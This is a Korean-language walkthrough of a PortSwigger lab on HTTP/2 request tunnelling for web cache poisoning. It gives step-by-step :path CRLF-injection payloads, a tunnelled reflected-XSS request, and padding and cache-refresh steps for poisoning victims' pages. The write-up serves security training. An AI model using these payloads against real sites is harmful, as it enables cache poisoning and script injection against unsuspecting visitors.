# HTTP/2 요청 터널링을 통한 웹 캐시 포이즈닝

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/advanced/request-tunnelling/lab-request-smuggling-h2-web-cache-poisoning-via-request-tunnelling)
- 난이도: 🔴 고급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

HTTP/2 요청 터널링으로 웹 캐시 오염.

## 풀이

`:path` 의사 헤더에 CRLF를 주입해 HEAD로 다른 응답을 터널링하고, 그 응답을 캐시에 심은 뒤 XSS를 반사시킨다.

1. `:path`로 주입 가능 확인(정상 요청선 유지):

```
Name:  :path
Value: /?cachebuster=1 HTTP/1.1\r\nFoo: bar
```

2. 메서드를 HEAD로 바꿔 다른 엔드포인트 응답을 터널링:

```
Name:  :path
Value: /?cachebuster=2 HTTP/1.1\r\nHost: YOUR-LAB-ID.web-security-academy.net\r\n\r\nGET /post?postId=1 HTTP/1.1\r\nFoo: bar
```

터널링된 응답이 보이면 성공(안 보이면 postId 변경).

3. `:path`에서 경로+cachebuster만 남기고 재전송 → 터널링 응답으로 캐시 오염 확인.
4. XSS 가젯을 찾는다: `GET /resources`가 `/resources/`로 리다이렉트된다. 쿼리스트링에 XSS를 넣어 터널링:

```
Name:  :path
Value: /?cachebuster=3 HTTP/1.1\r\nHost: YOUR-LAB-ID.web-security-academy.net\r\n\r\nGET /resources?<script>alert(1)</script> HTTP/1.1\r\nFoo: bar
```

5. 타임아웃이 나면 정상 `GET /` 응답의 `Content-Length`를 확인하고 `</script>` 뒤에 그만큼 패딩을 채워 터널 응답이 그 길이를 넘게 만든다.
6. 반사 확인 후 cachebuster를 빼고 반복 전송해 캐시를 오염시키고, 5초마다 유지하면 피해자 방문 시 `alert()`가 실행된다.

## 포인트

- `:path` 터널링으로 HEAD 응답에 임의 엔드포인트 응답을 끼워 넣어 캐시 오염.
- 반사 XSS 가젯 + 패딩으로 터널 응답 길이를 맞추는 것이 핵심.
